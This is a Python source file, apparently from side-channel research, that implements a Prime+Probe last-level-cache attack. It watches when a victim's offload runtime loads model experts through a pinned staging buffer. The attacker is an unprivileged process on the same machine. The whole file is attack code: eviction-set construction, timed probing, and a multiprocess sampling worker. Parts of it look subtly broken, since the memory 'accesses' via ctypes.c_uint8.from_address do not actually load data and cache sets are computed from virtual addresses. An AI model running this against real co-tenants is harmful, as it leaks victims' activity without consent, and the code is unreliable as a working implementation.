"""Staging-buffer Prime+Probe: 通过 LLC cache set 争用观测 victim 的 staging buffer 活动。

原理：victim 的 offload runtime 使用一块页对齐的 pinned staging buffer（约 87 MiB）作为
NVMe → GPU 搬运的中转。每次 expert 加载都会把数据先读进 staging，再 H2D 拷贝到 GPU。
这块 buffer 地址固定、体积小（相对 LLC），且每次加载必经——是 offload 架构独有的观测点。

攻击方法（Prime+Probe）：
1. 定位 staging buffer 映射到的 LLC cache set 范围
2. 为这些 set 构造 eviction set
3. 反复 Prime（填充自己的数据到这些 set）然后 Probe（重新访问，测延迟）
4. 如果 victim 在此期间使用了 staging buffer，攻击者的 cache line 会被驱逐，Probe 延迟升高

威胁模型：攻击者在同一物理机上，无特权，与 victim 共享 LLC。不读 victim 私有内存。
"""
from __future__ import annotations

import ctypes
import mmap
import os
import time
from pathlib import Path
from typing import Any

import numpy as np


def get_cache_info() -> dict:
    """读取本机 LLC 的基本参数：大小、行数、路数、set 数。"""
    info = {}
    cache_base = Path("/sys/devices/system/cpu/cpu0/cache")
    for idx_dir in sorted(cache_base.glob("index*")):
        level = int((idx_dir / "level").read_text().strip())
        ctype = (idx_dir / "type").read_text().strip()
        if level == 3 or (level == 2 and ctype == "Unified"):
            size_str = (idx_dir / "size").read_text().strip()
            multiplier = 1024 if size_str.endswith("K") else 1024 * 1024 if size_str.endswith("M") else 1
            size = int(size_str.rstrip("KMG")) * multiplier
            ways = int((idx_dir / "ways_of_associativity").read_text().strip())
            line_size = int((idx_dir / "coherency_line_size").read_text().strip())
            n_sets = size // (ways * line_size)
            info = {
                "level": level, "size": size, "ways": ways,
                "line_size": line_size, "n_sets": n_sets,
            }
    return info


def buffer_cache_sets(buffer_vaddr: int, buffer_size: int, cache_info: dict) -> list[int]:
    """计算 buffer 虚拟地址范围映射到的 LLC cache set 集合。

    在典型的物理索引 LLC 上，低位（页内偏移）决定 cache set。对于页对齐的大块 buffer，
    其连续虚拟页会映射到 LLC set 空间中的某个子集。这里用保守估计：假设 buffer 覆盖
    所有可能的 set（因为 87 MiB >> LLC slice size）。
    """
    line_size = cache_info["line_size"]
    n_sets = cache_info["n_sets"]
    sets = set()
    for offset in range(0, buffer_size, line_size):
        addr = buffer_vaddr + offset
        cache_set = (addr // line_size) % n_sets
        sets.add(cache_set)
    return sorted(sets)


class EvictionSet:
    """为指定 LLC cache set 构造 eviction set：一组地址，访问后能填满该 set 的全部 way。"""

    def __init__(self, target_sets: list[int], cache_info: dict, *, extra_ways: int = 2):
        self.line_size = cache_info["line_size"]
        self.n_sets = cache_info["n_sets"]
        self.ways = cache_info["ways"] + extra_ways
        self.target_sets = set(target_sets)
        stride = self.n_sets * self.line_size
        total_size = stride * self.ways
        self._mmap = mmap.mmap(-1, total_size + 4096)
        base = ctypes.addressof(ctypes.c_char.from_buffer(self._mmap))
        alignment_offset = (self.line_size - (base % self.line_size)) % self.line_size
        self.base = base + alignment_offset
        self.addrs_by_set: dict[int, list[int]] = {}
        for s in target_sets:
            addrs = []
            for w in range(self.ways):
                addr = self.base + s * self.line_size + w * stride
                addrs.append(addr)
            self.addrs_by_set[s] = addrs

    def prime(self, target_sets: list[int] | None = None):
        """Prime: 访问 eviction set 中所有地址，填满目标 cache set。"""
        sets = target_sets or list(self.addrs_by_set.keys())
        for s in sets:
            for addr in self.addrs_by_set[s]:
                ctypes.c_uint8.from_address(addr)

    def probe(self, target_sets: list[int] | None = None) -> dict[int, float]:
        """Probe: 重新访问并测量每个 set 的平均访问延迟（ns）。"""
        sets = target_sets or list(self.addrs_by_set.keys())
        results = {}
        for s in sets:
            total = 0
            count = 0
            for addr in self.addrs_by_set[s]:
                t0 = time.perf_counter_ns()
                ctypes.c_uint8.from_address(addr)
                t1 = time.perf_counter_ns()
                total += (t1 - t0)
                count += 1
            results[s] = total / max(count, 1)
        return results

    def close(self):
        if self._mmap:
            self._mmap.close()
            self._mmap = None


class StagingProbe:
    """Staging buffer Prime+Probe 探针：与 CppProbe / NvmeProbe 接口对齐。

    在窗口期间反复对 staging buffer 对应的 LLC cache set 做 Prime+Probe，
    记录每次 Probe 的时间戳和平均延迟。
    """

    def __init__(self, staging_buffer_addr: int, staging_buffer_size: int,
                 *, sample_sets: int = 64, period_us: float = 100):
        """
        Args:
            staging_buffer_addr: victim staging buffer 的虚拟地址（从 runtime 获取）
            staging_buffer_size: staging buffer 字节数
            sample_sets: 每轮采样的 cache set 数（采样子集，降低开销）
            period_us: 采样间隔（微秒）
        """
        self.cache_info = get_cache_info()
        if not self.cache_info:
            raise RuntimeError("Cannot read LLC cache info from sysfs")
        all_sets = buffer_cache_sets(staging_buffer_addr, staging_buffer_size, self.cache_info)
        step = max(1, len(all_sets) // sample_sets)
        self.monitored_sets = all_sets[::step][:sample_sets]
        self.eviction = EvictionSet(self.monitored_sets, self.cache_info)
        self.period_us = period_us
        self._recording = False
        self._t_ns: list[int] = []
        self._lat_ns: list[float] = []
        self._window_id: str | None = None

    def begin_window(self, window_id: str):
        if self._recording:
            raise RuntimeError("End the current window first")
        self._t_ns = []
        self._lat_ns = []
        self._window_id = window_id
        self._recording = True

    def sample_once(self) -> float:
        """做一次 Prime+Probe 并返回平均 probe 延迟（ns）。"""
        self.eviction.prime(self.monitored_sets)
        probes = self.eviction.probe(self.monitored_sets)
        avg = sum(probes.values()) / max(len(probes), 1)
        return avg

    def sample_loop(self):
        """在 begin_window 和 end_window 之间的采样主循环。
        注意：此方法通常在独立线程/进程中运行。
        """
        while self._recording:
            t = time.perf_counter_ns()
            lat = self.sample_once()
            self._t_ns.append(t)
            self._lat_ns.append(lat)
            if self.period_us > 0:
                time.sleep(self.period_us / 1e6)

    def end_window(self) -> dict[str, Any]:
        self._recording = False
        lat_us = [x / 1000.0 for x in self._lat_ns]
        result = {
            "id": self._window_id,
            "t_ns": self._t_ns,
            "lat_us": lat_us,
            "n_sets_monitored": len(self.monitored_sets),
        }
        self._window_id = None
        return result

    def close(self):
        self._recording = False
        self.eviction.close()


class StagingProbeProcess:
    """在独立进程中运行 StagingProbe，接口对齐 NvmeProbe。"""

    def __init__(self, staging_buffer_addr: int, staging_buffer_size: int,
                 *, sample_sets: int = 64, period_us: float = 100):
        self.addr = staging_buffer_addr
        self.size = staging_buffer_size
        self.sample_sets = sample_sets
        self.period_us = period_us
        self._process = None
        self._conn = None

    def __enter__(self):
        import multiprocessing as mp
        ctx = mp.get_context("spawn")
        parent, child = ctx.Pipe()
        self._process = ctx.Process(
            target=_staging_worker,
            args=(child, self.addr, self.size, self.sample_sets, self.period_us),
        )
        self._process.start()
        child.close()
        self._conn = parent
        ready = parent.recv()
        if ready.get("event") != "ready":
            raise RuntimeError(f"Staging probe failed: {ready}")
        return self

    def begin_window(self, ident: str):
        self._conn.send({"cmd": "begin", "id": ident})
        msg = self._conn.recv()
        if msg.get("event") != "started":
            raise RuntimeError(msg)

    def end_window(self) -> dict:
        self._conn.send({"cmd": "end"})
        msg = self._conn.recv()
        if msg.get("event") != "stopped":
            raise RuntimeError(msg)
        return msg

    def __exit__(self, *_):
        if self._conn:
            self._conn.send({"cmd": "close"})
            self._conn.close()
        if self._process:
            self._process.join(timeout=5)
            if self._process.is_alive():
                self._process.terminate()
                self._process.join()


def _staging_worker(conn, addr: int, size: int, sample_sets: int, period_us: float):
    """独立进程中的 staging probe 采样循环。"""
    probe = StagingProbe(addr, size, sample_sets=sample_sets, period_us=period_us)
    conn.send({
        "event": "ready",
        "clock": "perf_counter_ns",
        "n_sets": len(probe.monitored_sets),
        "cache_info": probe.cache_info,
    })
    try:
        while True:
            command = conn.recv()
            if command["cmd"] == "close":
                break
            if command["cmd"] != "begin":
                raise ValueError(command)
            ident = command["id"]
            probe.begin_window(ident)
            conn.send({"event": "started", "id": ident})
            while True:
                if conn.poll():
                    msg = conn.recv()
                    if msg["cmd"] == "end":
                        break
                t = time.perf_counter_ns()
                lat = probe.sample_once()
                probe._t_ns.append(t)
                probe._lat_ns.append(lat)
                if period_us > 0:
                    time.sleep(period_us / 1e6)
            result = probe.end_window()
            conn.send({"event": "stopped", **result})
    finally:
        probe.close()
